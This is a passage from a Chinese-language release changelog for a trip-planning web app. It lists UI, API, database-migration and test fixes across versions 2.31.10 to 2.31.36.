**daily-check autofix：拔 SW unhandled rejection + segments refetch debounce。**

### Sentry SW load failed (#7359874308 TypeError + #7355334934 SecurityError)

iOS Chrome 偶發「Script /sw.js load failed」TypeError / SecurityError，原本
`navigator.serviceWorker.getRegistration().then((reg) => reg.update())` 沒 `.catch`
→ unhandled promise rejection bubble 進 `auto.browser.global_handlers.onunhandledrejection`
上 Sentry。SW 是 enhancement，load failure 對真實 user 無 functional impact。

Fix：chain `.then((reg) => { if (reg) return reg.update(); }).catch(() => {})` 靜默吞下。
新增 source-grep regression test 防後續 refactor 又拔掉。

### Sentry N+1 #7475580989 `/api/trips/*/segments`

`useTripSegments` hook 內 `tp-entry-updated` / `tp-segment-updated` event handler
直接 trigger fetch，drag-reorder / batch save flow 連 dispatch 多個 event
→ 短時間內 5+ 個 `GET /segments` 觸發 Sentry N+1 偵測。

Fix：handler 內加 200ms debounce，cleanup 取消 pending timer。新增 2 個 unit test
（5 個 event in 200ms = 1 fetch、unmount 取消 pending refetch）。

### Skipped

- N+1 #7437512068 `/api/route?from=*&to=*` (/map, 32 spans)：MapPage 每 segment
  lazy fetch 是架構必要（IndexedDB cache + per-segment polyline）。0 user
  impact，HeadlessChrome e2e cold cache trigger。不修。

## [2.31.36] - 2026-05-17

**Refactor: DROP 6 dead trip fields + POI address normalize（雙 fix 同 PR）。**

### Part 1: DROP dead trip fields（migration 0068）

`trips` table 6 columns 自 v2.23.0 Google Maps Platform 切換後變 dead data — UI 收集
user 輸入存進 DB，但 backend 沒任何 logic 讀取此 column 影響行為（`recompute-travel.ts:146`
直接用 Haversine gate 決定 mode，沒讀 trip.default_travel_mode）。

**移除：**
- `default_travel_mode` TEXT
- `self_drive_enabled` INTEGER（0/1）
- `self_drive_pickup_at` TEXT
- `self_drive_return_at` TEXT
- `self_drive_pickup_location` TEXT
- `self_drive_return_location` TEXT

**Cleanup 範圍（11 files）：**
- migration 0068 + rollback
- `functions/api/trips.ts`：INSERT VALUES + VALID_TRAVEL_MODES + nullableStr helper + SELECT
- `functions/api/trips/[id].ts`：ALLOWED_FIELDS + validateEnumFields + VALID_TRAVEL_MODES
- `functions/api/trips/[id]/audit/[aid]/rollback.ts`：TABLE_COLUMNS.trips
- `src/types/trip.ts`：TripListItem + Trip interface
- `src/pages/EditTripPage.tsx`：state + form UI + read/write logic + TripApi/TravelMode type
- `src/pages/NewTripPage.tsx`：state + form UI + POST body
- `tests/api/trips-id.integration.test.ts` + `tests/api/trips.integration.test.ts` + `tests/unit/map-row.test.js` + `tests/e2e/api-mocks.js`

**Deploy 順序（用戶選「單 PR」path）：**
1. backend code 不再 read/write 此 6 columns（同 PR）
2. merge PR + CF Pages auto-deploy
3. apply migration 0068（DROP COLUMN）— 因 columns 都 nullable + 無 FK + 無 NOT NULL，race window 不會炸。

SQLite 不允許 DROP COLUMN 當 index reference，migration 先 `DROP INDEX IF EXISTS idx_trips_self_drive_enabled`（migration 0052 創立）再 DROP COLUMN。

### Part 2: POI address normalize（fix 「736 號號地下一層」doubled char）

**Bug**：Google Places API 偶有 user-submitted typo 含 doubled admin suffix
（「號號」/「縣縣」/「市市」等）。prod-found case：search「熊越岳」回 raw address
「242 台灣新北市新莊區幸福路 736 號號地下一層」— 「號」字 doubled。

**Fix：**
1. `src/lib/maps/normalize-address.ts`（新）— `normalizePoiAddress` helper：
   - Collapse consecutive admin/positional suffix chars（號 / 号 / 縣 / 県 / 市 / 区 /
     區 / 鎮 / 鄉 / 村 / 里 / 路 / 街 / 巷 / 弄 / 町 / 丁）
   - Collapse 連續逗號（含全形「，」）
   - Collapse 連續空白
   - Trim 頭尾
2. `src/server/maps/google-client.ts` searchPlaces + getPlaceDetails return 邊界 apply
   → 後續 INSERT/UPDATE 路徑 inherit clean data
3. `functions/api/_poi.ts` `normalizeFindOrCreatePoiPayload` 也 apply（防 direct INSERT 漏）
4. `scripts/backfill-poi-addresses.ts`（新）— 一次性 backfill existing pois.address
   row。Idempotent，支援 `--local` / `--remote` × `--dry-run` / `--apply`。

**Test：** `tests/unit/normalize-address.test.ts` 新（23 cases）：
- 11 cases doubled admin suffix collapse（含 prod-found case + 日文 kanji 区/県/号/町/丁）
- 4 cases non-admin 字不 collapse regression（化學詞 / 已乾淨 / 街口）
- 4 cases comma + whitespace cleanup
- 4 cases null / empty / non-string

1675 unit test 全綠 + typecheck clean。

**Backfill 操作（merge 後）：**
1. `bun scripts/backfill-poi-addresses.ts --dry-run --remote` 確認 candidates
2. `bun scripts/backfill-poi-addresses.ts --apply --remote` 執行

## [2.31.35] - 2026-05-17

**Fix: CollabPanel avatar initial 用 displayName（與 TripsListPage 一致）。**

Bug #136（mobile prod QA found）：`/trip/.../collab` 「擁有者」row email lean.lean@gmail.com，
avatar 顯「L」(email[0])。但 TripsListPage / Sidebar 用 displayName 顯「R」(Ray)。Memory
rule「avatar 一律用帳號名稱第一字母（不是 email）」CollabPanel 漏對齊。

Root cause：`functions/api/permissions.ts` GET endpoint SELECT 只取 `u.email`，沒帶
`u.display_name` → frontend Permission type 沒 displayName 欄位 → CollabPanel.tsx 直接
`p.email.charAt(0).toUpperCase()`。

**Fix（3-file change）：**
1. `functions/api/permissions.ts` SELECT 加 `u.display_name`（deepCamel → `displayName`）
2. `src/types/api.ts` `Permission` 加 `displayName?: string | null`
3. `src/components/trip/CollabPanel.tsx` initial logic：`(p.displayName?.trim() || p.email).charAt(0).toUpperCase()`

**Test：** `collab-panel-avatar-display-name.test.ts`（4 cases）— backend SELECT / type /
panel logic / regression。1655 全綠 + 3 api integration test 全綠。

**Deploy 順序：** backend deploy 先（frontend type 是 optional fallback 安全），rollout 自然
合流。

## [2.31.34] - 2026-05-17

**Fix: DeveloperAppsPage mobile 缺 GlobalBottomNav 5-tab。**

Bug #135（mobile prod QA found）：`/developer/apps` mobile (375x812) 底部沒 5-tab nav，
user 只能透過 back button 切其他 page。其他 page（AccountPage / PoiFavoritesPage /
DeveloperAppNewPage 等）都傳 `bottomNav` prop，這頁漏。一致性 bug。

Root cause：`DeveloperAppsPage` 的 AppShell 只傳 `sidebar` + `main`，沒 `bottomNav`。
DeveloperAppNewPage 已對 — 同類型 dev page 沒對齊。

**Fix：** 加 import GlobalBottomNav + useCurrentUser → `bottomNav={<GlobalBottomNav authed={!!user} />}`。

**Test：** `developer-apps-page-bottom-nav.test.ts`（4 cases）— import / hook / prop /
regression sidebar。1651 全綠。

## [2.31.33] - 2026-05-17

**Fix: AddStopPage bottom counter mobile overflow 簡化為「→ DAY NN」。**

Bug #134（mobile prod QA found）：`/trip/.../add-stop?day=1` bottom counter
「已選 0 個 · 將加入 DAY 01 · 7/29（三）」248px 文字 > 191px counter container
（mobile 375x812 viewport）→ overflow 57px → ellipsis 切「... · ...」。

Root cause：counter 嵌入完整 `dayLabel`（含 date + weekday）。Page header 上方已顯
完整 dayLabel，counter 不必重複。

**Fix：** counter 簡化 `「已選 N 個 → DAY NN」` 短 day index（取 dayNum padStart）。
Date + weekday 仍由 page header 提供，user 不會遺失 context。

**Test：** `add-stop-counter-shorten.test.ts` 新（3 cases）+ 修 existing
`add-stop-page-region-filter.test.ts` 期望從「· 將加入」改「→ DAY」。1647 全綠。

## [2.31.32] - 2026-05-17

**Fix: PoiFavoritesPage 只有 1 region 時 hide region 篩選 row。**

Bug #133（mobile prod QA found）：`/favorites` page region filter row 顯「全部 3 / 其他 3」。
3 個 POI 全部 derive 進「其他」region bucket（沒任何 POI 配進 visible region）→ 兩個
tab count 完全等價 → user 看到「全部 / 其他」兩 chip 困惑「該選哪個」。

Root cause：`regionOptions` length 1 時 render row 顯「全部 N」+「{region} N」兩 chip
但 count 等價，filter 無意義（點任一都看到全部 3 POI）。

**Fix：** `regionOptions.length >= 2` guard — 只有 ≥2 region group（有實際 filter 意義）
才 render row。單 group → hide row（節省空間）。

**Test：** `favorites-region-row-hide-single.test.ts` 新（3 cases）+ 修 existing
`poi-favorites-page-region-pill.test.tsx` + `poi-favorites-page-hierarchy.test.tsx` 用
≥2 region fixtures。1644 全綠。

## [2.31.31] - 2026-05-17

**Fix: trips list card meta mobile 仍 overflow，對齊 mockup 拔 memberCount。**

Bug #132（mobile prod QA found）：v2.31.30 desktop 修好「重複出發日」（176px card 不再切），
但 mobile 2-col grid 切換 viewport 後 card width 117px，meta「由你建立 · 7/29 – 8/2 · 1 旅伴」
136px → overflow 19px → ellipsis 切成「... · 1 ...」。

Root cause：v2.31.30 把 memberCount 也加進 cardMeta — `{range} · {members} 旅伴`。
但 mockup spec line 5920 / 6213 是「{owner} · 7/29 出發」沒 memberCount。我加的
memberCount 撐破 mobile card width。

**Fix：** cardMeta 簡化為 `range / startMD` fallback chain，拔掉 memberCount path。
對齊 mockup spec。Desktop / mobile 都 fit。

**Test：** `trips-list-card-meta.test.ts` 加 regression 釘住 `not.toMatch(/range && members/)`
+ `not.toMatch(/trip\.memberCount/)`；`trips-list-page.test.tsx:92` 期望改回「7/26 – 7/30」。

**Lesson learned：** v2.31.30 desktop 驗證 OK 就 ship，沒查 mobile responsive 是疏忽。
日後 trips list / favorites / explore 等 grid layout 改動需 desktop + mobile 雙驗證。

## [2.31.30] - 2026-05-17

**Fix: trips list card meta 移除重複出發日（range 已含起始日）。**

Bug #131（prod QA found）：trips list `/trips` card 2「2026 沖繩五日自駕遊行程表」
meta 顯「由你建立 · 7/29 出發 · 7/29 – 8/2」被 ellipsis 切成「由你建立 · 7/29 出發 · 7/29 – ...」。
其他 card 因為文字較短沒被切，視覺不一致。

Root cause：`cardMeta()` 邏輯 `startMD && range` → `${startMD} · ${range}` 重複 —
「7/29 出發」是起始日，「7/29 – 8/2」range 也含起始日。資訊重複且擠爆 176px card
（meta 文字實際 183px > card 176px = 7px overflow）。

**Fix：** 移除 startMD + range 並列。改成優先順序：
- range + members → `{range} · {members} 旅伴`
- range → `{range}`
- startMD → `{startMD}`（沒 endDate 才 fallback「7/29 出發」）
- members → `{members} 旅伴`

**Test：** `trips-list-card-meta.test.ts` 加 regression 釘住「不再 `startMD && range`」；
`trips-list-page.test.tsx:92` 期望從「7/26 出發 · 7/26 – 7/30」改「7/26 – 7/30 · 2 旅伴」
（sample 含 memberCount: 2）。

## [2.31.29] - 2026-05-17

**Fix: EditEntryPage prev header displayTitle 從 master.name 計算（v2.31.28 follow-up）。**

Bug #130（prod verify 抓到）：v2.31.28 deploy 後 trip `/trip/.../stop/420/edit`
mode header 仍顯「從「抵達那霸機場」移動」，沒對齊 TimelineRail「那霸機場」。

Root cause：v2.31.28 用 `getTimelineEntryDisplayTitle(prev)` 期望 prev 物件帶
`displayTitle` 欄位，但 `src/lib/mapDay.ts` 的 `toTimelineEntry` 是 **frontend-only**
mapper（只在 `DaySection.tsx` 內呼叫）。EditEntryPage 直接 fetch `/api/trips/:id/days/:dayNum`
拿到的 raw response 沒 `displayTitle` 欄位 → fallback 取 `prev.title` = 「抵達那霸機場」。

**Fix：** 直接用 `getStopDisplayTitle({title, poiName: prev.master?.name})`
重算 — 這跟 `mapDay.ts:230` 內部規則一致（master.name ?? title）。Backend response
帶 `master.name = "那霸機場"`，計算結果即「那霸機場」。

**Test：** `tests/unit/edit-entry-prev-display-title.test.ts` 更新（4 cases）：
import `getStopDisplayTitle` / 用 `poiName: prev.master?.name` / `setPrevEntry({title: derivedTitle})`
/ retain `prev.title` fallback。

**Lesson learned：** mapDay 是 frontend-only mapper，backend day endpoint 不算
displayTitle。日後跟 mapDay 對齊的邏輯不應假設 backend response 帶 `displayTitle`，
應直接從 raw 欄位（title / master.name / poi.name 等）重算。

## [2.31.28] - 2026-05-17

**Fix: EditEntryPage 「從「prev」移動」header 改用 displayTitle 與 TimelineRail 對齊。**

Bug #129（prod QA found）：trip `/trip/.../stop/420/edit` mode section header
顯示「從「抵達那霸機場」移動」，但 TripPage TimelineRail 同一 entry 顯示
「那霸機場」（POI name 優先）。同一 entry 兩處 UI 名稱不一致，使用者困惑。

Root cause：`mapDay.ts` 計算 `displayTitle = poiName ?? title`，TimelineRail
用 `getTimelineEntryDisplayTitle` 取 displayTitle，但 `EditEntryPage.tsx` 直接
讀 `prev.title` raw 欄位 → 跳過 displayTitle 推導。`DayApi.timeline` type 也
沒宣告 `displayTitle?` → backend 回傳的 displayTitle 被 silent drop。

**Fix：**
- import `getTimelineEntryDisplayTitle` from `src/lib/stopDisplay`。
- `DayApi.timeline` type 加 `displayTitle?: string | null` 欄位。
- `setPrevEntry({ id, title: getTimelineEntryDisplayTitle(prev) })` —
  state 儲存 derived 顯示用 title（不再儲存 raw title）。
- 渲染端 `從「{prevEntry.title}」移動` 維持不變。

**Test：** `tests/unit/edit-entry-prev-display-title.test.ts`（新）— 4 cases：
import / type / setPrevEntry helper 用法 / render header pattern。

## [2.31.27] - 2026-05-17

**Fix: chat AI 健檢 user message 顯短摘要而非整個 system prompt（v2.31.18 follow-up）。**

Bug #128（prod QA found）：user trigger AI 健檢 → `trip_requests.message`
寫整個 `HEALTH_CHECK_MESSAGE` system prompt（含 5 維度 + JSON schema + 範例
+ 「若行程無問題回 []」等）→ chat UI 直接 render `row.message` → user
看到一大坨雜訊。v2.31.18 fix 了 reply（buildHealthCheckSummary），但 message
還是 raw prompt。

Root cause：`src/pages/ChatPage.tsx` `buildPairsFromRequest` 直接用
`row.message` 當 user message text，沒偵測 AI 健檢 prefix。

**Fix：**
- `buildPairsFromRequest` 偵測 `row.message.startsWith('[AI 健檢]')` →
  `displayText = '已觸發 AI 行程健檢'` 短摘要。
- 其他 message 維持原 `row.message`。
- 完整 prompt 仍存 `trip_requests.message` → api-server 拿到完整 text
  送 Claude（沒影響 backend 邏輯）。

**Test：** `tests/unit/chat-ai-health-user-message.test.ts`（新）— 4 cases：
prefix 偵測 + 短摘要文案 + regression (其他 message 維持) + push displayText。

## [2.31.26] - 2026-05-17

**Fix: sanitizeHtml 允許 SPA 相對路徑 href（v2.31.18 follow-up）。**

Bug #127（prod QA found，v2.31.18 fix #115 完整驗證後發現的次級 issue）：
v2.31.18 backend AI 健檢 reply 改寫為 user-friendly summary + markdown link
`[前往健檢報告 →](/trip/:id/health)`，prod 驗證 chat 顯示「AI 健檢完成 —
發現 8 個 finding（high 4 · medium 3 · low 1）。\n\n前往健檢報告 →」— 但
inner HTML 是 `<a>前往健檢報告 →</a>` **沒有 href**！link 看起來是 link
但點不下去。

Root cause：`src/lib/sanitize.ts` line 44 allowed href regex
`/^(https?:|tel:|mailto:|#)/` 只接受絕對 URL / hash anchor，**相對路徑
`/trip/:id/health` 被 strip 掉**。

**Fix：** allowed regex 加 `|\/(?!\/)` — 允許 `/path` 拒絕 protocol-relative
`//host`（會打到不同 host = security 漏洞）。

**Test：** `tests/unit/sanitize-href-relative.test.ts`（新）— 8 cases：
SPA 相對路徑 + query/hash + protocol-relative regression + javascript:
regression + data: regression + https/mailto/tel 保留。

## [2.31.25] - 2026-05-17

**Fix: dark mode 跨 page 沒套用 body.dark class（嚴重 UX bug）。**

Bug #126（prod QA found）：user `/account/appearance` 切「深」mode 後，
localStorage `tp-color-mode` 正確存「dark」，但切到 `/trips` `/chat`
`/favorites` `/explore` 等 page 後 `body.dark` class 沒套用 → page bg
還是 light cream。dark mode 切換只在 AppearanceSettingsPage / TripPage /
GlobalMapPage 三處有效。

Root cause：`useDarkMode` hook 只在 ThemeToggle / TripPage / GlobalMapPage
三 component mount，其他 page (TripsListPage / ChatPage / PoiFavoritesPage /
ExplorePage / etc.) 無 init body.dark class。

**Fix：** 加 root-level `<DarkModeInit />` component（call `useDarkMode()`
+ return null）mount 在 `main.tsx` 內 `<BrowserRouter>` 之下、`<Routes>` 之外，
確保每次 page mount 都 init body.dark class from localStorage。

**Test：** `tests/unit/main-dark-mode-init.test.ts`（新）— 3 cases：
import useDarkMode + DarkModeInit 定義 + root render 含 component。

## [2.31.24] - 2026-05-17

**Fix: 日本 24h POI 顯示日文「24時間」改為中文「24 小時」。**

Bug #125（prod QA found）：那霸機場 timeline expand 顯示「★ 4.1 · 24時間」
— `24時間` 是 Google Places 對日本 24h 商家回的日文 raw（同 24 hour）。
中文 UI 顯日文「時間」字眼不一致，user 看了會困惑。

**Fix：** `src/lib/poiHours.ts` `condenseHours` 加 special case：
`/^24\s*時間(?:営業)?$/` → `'24 小時'`。涵蓋三種形式：
- `24時間` → 24 小時
- `24 時間`（含空格）→ 24 小時
- `24時間営業` → 24 小時

**Test：** `tests/unit/poiHours.test.ts` 4 個新 cases（3 個轉換 + 1 個
「24小時」中文保留 regression）。

## [2.31.23] - 2026-05-17

**Fix: transport POI label 統一為「交通」（之前 TimelineRail 顯「移動」與其他 4 處不一致）。**

Bug #124（prod QA found）：那霸機場 POI（type='transport'）在 TripPage
TimelineRail 顯「那霸機場 移動 · ★ 4.1」，但 EditEntryPage 同 POI 顯「交通」。
4 處 POI_TYPE_LABEL mapping（poiCategory.ts / TimelineRail / EditEntryPage /
其他）都用「交通」，只有 `timelineUtils.ts` `deriveTypeMeta` line 140 用
「移動」造成不一致。User 連續 click 進去看到不同 label confuse。

**Fix：**
- `src/lib/timelineUtils.ts` line 140 `poiType === 'transport'` 返「移動」→
  「交通」對齊 canonical POI_TYPE_LABELS。
- line 157 text-based「開車/drive」keyword 偵測仍返「移動」（描述 segment
  travel 行為而非 POI 屬性，保留）。

**Test：** `tests/unit/timeline-transport-label.test.ts`（新）— 4 cases：
transport POI → 交通 + 不再返移動 + text-based keyword 仍返移動 +
其他 poiType regression（hotel/restaurant/attraction）。

## [2.31.22] - 2026-05-17

**Fix: ExplorePage category filter 0 結果補 empty state。**

Bug #123（prod QA found）：搜尋「拉麵」→ 切到「景點」filter chip → 0 個
結果，grid 完全空白，user 不知如何救回（要點別 chip）。

**Frontend：**
- `src/pages/ExplorePage.tsx` `filtered.length === 0` 時 conditional render
  empty state：`沒有符合「{CATEGORY_LABELS[category]}」的結果。試試其他分類
  或回到「為你推薦」。` + 「回到為你推薦」button onClick `setCategory('all')`。
- CATEGORY_LABELS map（all / attraction / food / hotel / shopping → 為你推薦
  / 景點 / 美食 / 住宿 / 購物）。
- CSS 新規則 `.explore-filter-empty`（dashed border placeholder）+
  `.explore-filter-empty-reset`（accent pill button）。

**Test：** `tests/unit/explore-filter-empty-state.test.ts`（新）— 4 cases：
conditional 結構 + 文案含「沒有符合」+ CATEGORY_LABELS 五個 mapping +
reset CTA onClick + CSS rule 存在。

## [2.31.21] - 2026-05-17

**Fix: AddPoiFavoriteToTrip 結束時間 helper text 文字殘缺。**

Bug #122（prod QA found）：`src/pages/AddPoiFavoriteToTripPage.tsx`
line 557 「可空 — 依停留時間預估推」缺字，對齊 line 544 開始時間
「可空 — 依景點類型自動推算」風格改為「可空 — 依停留時間自動推算」。

**Test：** `tests/unit/add-favorite-to-trip-helper-text.test.ts`（新）—
3 cases：新文案存在 + 殘缺文案不存在 + 開始時間 helper regression。

## [2.31.20] - 2026-05-17

**Fix: ExplorePage 搜尋結果 card 顯示中文 type label。**

Bug #121（prod QA found）：搜尋「拉麵」結果三張卡分別顯 `RAMEN_RESTAURANT`、
`RESTAURANT`、`RAMEN_RESTAURANT` — Google Places primary type raw enum
直接 dump 出來，對中文使用者無意義且不一致（同類別出 2 種 enum）。

Root cause：`src/pages/ExplorePage.tsx` line 736 直接 render
`{poi.category || 'POI'}`，沒走 `POI_TYPE_LABELS[mapNominatimCategory(...)]`
helper 把 Google Places 細分 type → Tripline whitelist enum → 中文 label。
Helper 都已存在於 `src/lib/poiCategory.ts`（AddStopPage / ChangePoiPage
都已用），ExplorePage 漏 import + 漏 call。

**Frontend：**
- `src/pages/ExplorePage.tsx` import 加 `POI_TYPE_LABELS`，poi-category div
  改用 `POI_TYPE_LABELS[mapNominatimCategory(poi.category)] ?? 'POI'`。

**Test：** `tests/unit/explore-page-category-label.test.ts`（新）—
import 含 POI_TYPE_LABELS + poi-category 走 helper + 不再 raw render
poi.category + fallback 'POI' 保留。4 cases。

## [2.31.19] - 2026-05-17

**Fix: PoiFavoritesPage 主收藏頁 card 補回 ★ rating 顯示。**

Bug #120（prod QA found）：v2.31.17 補了 backend poi-favorites GET SELECT
含 `p.rating AS poi_rating` + AddStopPage / ChangePoiPage favorites card 的
★ N.N · address conditional 顯示。**忘了主收藏頁 `/favorites` PoiFavoritesPage**
— card 三張都只顯 type chip / name / address / usage badge，沒有 ★ rating，
雖然 backend 早已回 `poiRating: 4.1`。

**Frontend：**
- `src/pages/PoiFavoritesPage.tsx` `PoiFavoriteRow` interface 加
  `poiRating?: number | null`。
- card body 加 `★ N.N · address` conditional：rating 存在則「★ 4.1 · 地址」，
  缺則只顯地址。
- CSS 新增 `.favorites-card .poi-rating`（accent 色 weight 600）+
  `.poi-meta-sep`（muted 色）。

**Test：** `tests/unit/poi-favorites-page-rating.test.ts`（新）— interface
含 poiRating + card conditional render + 分隔符 + CSS rule 存在。4 cases。

## [2.31.18] - 2026-05-17

**Fix: AI 健檢 reply 在 chat 顯示為 raw JSON array。**

Bug #115（prod QA found）：使用者觸發 AI 健檢後，chat 的 assistant
bubble 直接 dump 一大坨 `[{"severity":"high","dimension":"distance",...}]`
原始 JSON，使用者完全看不懂這是什麼、要怎麼處理。

Root cause：Claude prompt 規定回純 JSON array（給 `applyHealthCheckCompletion`
parse 進 `trip_health_reports.findings_json`），但 `trip_requests.reply`
維持原樣，chat UI 又把 `row.reply` 當 markdown 渲染 → user 看到 raw JSON。

**Fix（backend only）：**
- `functions/api/requests/[id]/index.ts` `applyHealthCheckCompletion`
  在 UPDATE `trip_health_reports` 之後同時 UPDATE
  `trip_requests SET reply = <user-friendly summary>`：
  - 完成 0 findings：`AI 健檢完成 — 行程沒發現問題。\n\n[前往健檢報告 →](/trip/:id/health)`
  - 完成 N findings：`AI 健檢完成 — 發現 N 個 finding（high H · medium M · low L）。\n\n[前往健檢報告 →](/trip/:id/health)`（severity 0 的層級不列）
  - failed：`AI 健檢失敗 — <err>\n\n可重新觸發：[前往健檢報告](/trip/:id/health)`
- 原 raw findings 保留在 `trip_health_reports.findings_json`（健檢全頁讀此），
  chat reply 只保留人話 summary。
- 新 helper `buildHealthCheckSummary` + `rewriteRequestReply`。

**Test：** `tests/unit/health-check-chat-reply-rewrite.test.ts`（新）—
完成/失敗兩條 branch 各驗 UPDATE call + summary 內容 + markdown link。

## [2.31.17] - 2026-05-17

**Fix: AddStopPage / ChangePoiPage favorites card 補回 ★ rating 顯示。**

Bug #114（prod QA found）：v2.31.10/11 因為 `functions/api/poi-favorites.ts`
SELECT 沒拿 `p.rating`，favorites card 顯示孤兒 star icon（icon 後接 address
看起來像 broken）— 當時的修法是直接拔掉 star icon、保留 address。本版補回
backend SELECT 並把 frontend favorites card 改成跟 search card 一致：rating
存在則顯 `★ N.N · address`，否則只顯 address。

**Backend：**
- `functions/api/poi-favorites.ts` GET SELECT 補 `p.rating AS poi_rating`
  （deepCamel 自動轉成 response 的 `poiRating`）。

**Frontend：**
- `src/types/api.ts` `PoiFavorite` interface 加 `poiRating?: number | null`。
- `src/pages/AddStopPage.tsx`：
  - `PoiFavoriteRow` interface 加 `poiRating?: number | null`。
  - `normalizePoiFavorites` 抽 `item.poiRating`（camelCase）+ `item.poi_rating`
    （snake_case fallback，防 backend 沒同步 deploy）。
  - favorites card body 改成 `★ N.N · address` conditional，rating 不存在
    時只顯 address。
- `src/pages/ChangePoiPage.tsx` favorites card 同 AddStopPage 一致改法。

**Tests：**
- `tests/unit/poi-favorites-select-rating.test.ts`（新）— GET SELECT 含
  `p.rating AS poi_rating` regression + 原 pois 欄位不被誤刪。
- `tests/unit/add-stop-page-rating-and-title.test.ts` v2.31.17 section 加
  `PoiFavoriteRow.poiRating` + `normalizePoiFavorites` camelCase/snake_case
  fallback 驗證 + favorites card 從「不該有 star」反轉為「rating 存在才
  render star」。
- `tests/unit/change-poi-page-rating-and-title.test.ts` 同步反轉 + 驗
  `src/types/api.ts` PoiFavorite 含 `poiRating`。

## [2.31.16] - 2026-05-16

**Fix: EntryActionPage Day picker 永遠顯示「空」即使 day 有 stops。**

Prod QA 抓到 `/trip/:id/stop/:eid/copy` 和 `/move` 的 day picker 每個 Day 顯示「空」，誤導 user 以為所有 day 都沒 stops。Root cause：fetch `/api/trips/:id/days`（no `?all=1`）讀 `d.entryCount`，但 backend 該端點不回此欄位 → 永遠 undefined → fallback 0 → UI 顯「空」。

### Changed

- `src/pages/EntryActionPage.tsx`：改用 `/days?all=1` endpoint（已存在），用 `Array.isArray(d.timeline) ? d.timeline.length : 0` 算 stopCount
- `DaysApiRow` type 加 `timeline?: unknown[]`（取代 dead `entryCount` field）

### Added

- `tests/unit/entry-action-page-stop-count.test.ts` — 3 cases

## [2.31.15] - 2026-05-16

**Fix: EditTripPage 「預設交通方式」永遠顯示「自駕」即使 trip 真實是 walking/transit — defaultTravelMode camelCase read。**

Prod QA sweep 抓到 EditTripPage `TripApi` 仍含 snake_case `data_source` / `default_travel_mode`，read 時 `data.default_travel_mode` 永遠 undefined（backend 經 deepCamel 是 `defaultTravelMode`），fallback `'driving'` → UI 「預設交通方式」永遠顯示「自駕」。Driving trip 因 fallback 巧合正確 mask 此 bug；walking/transit trip user 看到錯誤 default。

同 #573 / #574 camelCase 對齊 bug 家族。

### Changed

- `src/pages/EditTripPage.tsx::TripApi` 改 camelCase（`defaultTravelMode` / `dataSource`）
- Read path `data.defaultTravelMode` + `original.defaultTravelMode`
- Write path 維持 `body.default_travel_mode`（backend `WRITABLE_FIELDS` allow-list 是 snake_case）

### Added

- `tests/unit/edit-trip-page-default-travel-mode.test.ts` — 3 cases

## [2.31.14] - 2026-05-16

**Fix: AI 健檢 findings 的「前往景點」/「前往 Day」按鈕永不 render — actionTarget camelCase 對齊。**

Prod QA tour 抓到 AI 健檢 findings 沒有可點的「前往景點」/「前往 Day」 navigation button，即使 backend 有 `actionTarget: { day, entryId }` 資料。同 #573 EditTripPage 一樣的 camelCase 對齊 bug 家族。

Frontend `Finding` type 寫 `action_target?: { day?, entry_id? }` (snake_case)，6 處 reference 都 snake；backend 經 `deepCamel` 回 `actionTarget: { day, entryId }` (camel) → `f.action_target?.entry_id` 永遠 undefined → button condition 永不 true → 不 render。

### Changed

- `src/pages/TripHealthCheckPage.tsx::Finding.actionTarget` 改 camelCase
- 6 處 reference 改用 `f.actionTarget?.entryId` / `f.actionTarget?.day`
- `tests/unit/trip-health-check-page.test.tsx` mock data 改 camelCase（對齊真實 API response shape）

### Added

- `tests/unit/health-finding-action-target-camel.test.ts` — 4 cases

## [2.31.13] - 2026-05-16

**Fix: EditTripPage destinations 沒從 backend load — 顯示「尚無目的地」。**

Prod QA 抓到 `/trip/:id/edit` 顯示「尚無目的地」即使行程明明有 destinations。Backend GET `/api/trips/:id` 經 `deepCamel` 回 `destinations: [{destOrder, name, lat, lng, dayQuota, subAreas}]`，但 EditTripPage `TripDestApi` type 寫死 snake_case + filter 用 `typeof d.place_id === 'number'`（`trip_destinations` 表沒此欄位）→ 永遠 false → 全 filter 掉。

### Changed

- `src/pages/EditTripPage.tsx::TripDestApi` 對齊 backend camelCase：`destOrder` / `dayQuota` / `subAreas`
- Filter logic 改 `typeof d.name === 'string' && d.name.trim().length > 0` (對齊 backend `isValidDestination`)
- 既有 dest map 用 synthetic `existing-${destOrder}-${name}` 當 React key（backend `trip_destinations` 表沒 place_id 欄位）

### Added

- `tests/unit/edit-trip-page-destinations-load.test.ts` — 3 cases

## [2.31.12] - 2026-05-16

**Fix: ExplorePage POI 卡片真的接 Google rating。**

ExplorePage POI 卡片 rating meta 寫死 placeholder「探索更多評論」。Comment 寫「真實 rating 待 backend 提供」— 但 v2.23.0 google-maps-migration 後 backend `PoiSearchResult.rating` 已含 Google rating，UI 沒對齊。

### Changed

- `src/pages/ExplorePage.tsx`：`<span>{typeof poi.rating === 'number' ? poi.rating.toFixed(1) : '探索更多評論'}</span>`
- 過時 comment 改成現況註解

### Added

- `tests/unit/explore-page-rating-display.test.ts` — 2 cases

## [2.31.11] - 2026-05-16

**Fix: ChangePoiPage 同樣的 search rating + section title + favorites star bug。**

v2.31.10 修了 AddStopPage，prod QA 順手測 `/trip/:id/stop/:eid/change-poi` 發現完全相同 3 個 bug（copy-paste pattern）：

1. Section title 寫死「熱門景點 · {region}」
2. Search card 孤兒 star icon
3. Favorites card 孤兒 star icon

修法同 v2.31.10：

### Changed

- `src/pages/ChangePoiPage.tsx` section title `query.trim().length >= 2 ? '搜尋結果' : '熱門景點'`
- Search card 條件 render `★ {rating.toFixed(1)} · address`（ChangePoiPage `normalizeSearchResults` 用 cast，rating 已含）
- Favorites card 暫拔 star（task #114 backend SELECT 補後再恢復）
- 新 CSS class `.tp-change-poi-card-meta-sep`

### Added

- `tests/unit/change-poi-page-rating-and-title.test.ts` — 3 cases

## [2.31.10] - 2026-05-16

**Fix: add-stop 搜尋 rating 顯示 + section title 條件化。**

Prod QA 抓到 `/trip/:id/add-stop` 三個小 bug：

1. **Section title 寫死「熱門景點 · {region}」**：搜尋「美麗海」回 2 個 POI，標題仍顯示「熱門景點」誤導 user。
2. **Card star icon 沒值**：`<Icon name="star" />` 後面直接接 address fragment，看起來像 broken display。Backend 其實有回 `rating: 4.6`，但 `normalizeSearchResults` 沒抽出來。
3. **Favorites tab 同樣 broken star**：poi-favorites API 沒回 rating（schema 有 `pois.rating` 但 SELECT 沒拿），導致 favorites card 也是孤兒 star。Follow-up #114 處理 backend SELECT。

### Changed

- `src/pages/AddStopPage.tsx::normalizeSearchResults` 加 `rating: typeof item.rating === 'number' ? item.rating : undefined`
- Search card meta：`{typeof r.rating === 'number' && ⟨★ {r.rating.toFixed(1)} · separator⟩} <span>{poiMeta(...)}</span>`
